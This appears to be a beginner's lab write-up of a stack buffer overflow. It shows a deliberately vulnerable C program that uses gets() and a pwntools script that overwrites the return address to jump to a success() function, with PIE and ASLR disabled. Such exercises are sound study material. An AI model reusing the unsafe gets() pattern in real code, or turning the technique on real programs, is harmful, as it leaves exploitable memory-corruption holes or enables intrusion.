
## Code analysis
```c
#include <stdio.h>
#include <string.h>

void success(void)
{
    puts("You Hava already controlled it.");
}

void vulnerable(void)
{
    char s[12];

    gets(s);  <- the use of vulnerable function
    puts(s);

    return;
}

int main(int argc, char **argv)
{
    vulnerable();
    return 0;
}
```
gets function does not check the size limit it of destination.

## Exploit phase

since we control the input, we can control the stack writing pass the char array size and overwriting the return address, Now we can control the program flow.
### Seeing the stack structure in GDB
![](pics/Pasted%20image%2020260514074700.png)
we can see that our input `AAAA` in the stack `0x41414141`.
we can see the return address to the main also on the stack in little endian`0x00401183 0x00000000` so we need to craft a payload that input As until we reach the start of the return address then overwrite in little endian with the success function address.

### finding the success function address
![](pics/Pasted%20image%2020260514075058.png)
There is our address `0x0000000000401136`

## exploit code
```python

from pwn import *

sh = process('./a.out')

success_addr = 0x0000000000401136

# I am on 64 bit machine thats why I used p64()
payload = b'a' * 20 + p64(success_addr)
print(p64(success_addr))

sh.sendline(payload)
sh.interactive()
```

## Note 
make sure that the PIE , ASLR are turned off so the functions address do not change on you
![](pics/Pasted%20image%2020260514075402.png)


## Result
![](pics/Pasted%20image%2020260514075435.png)
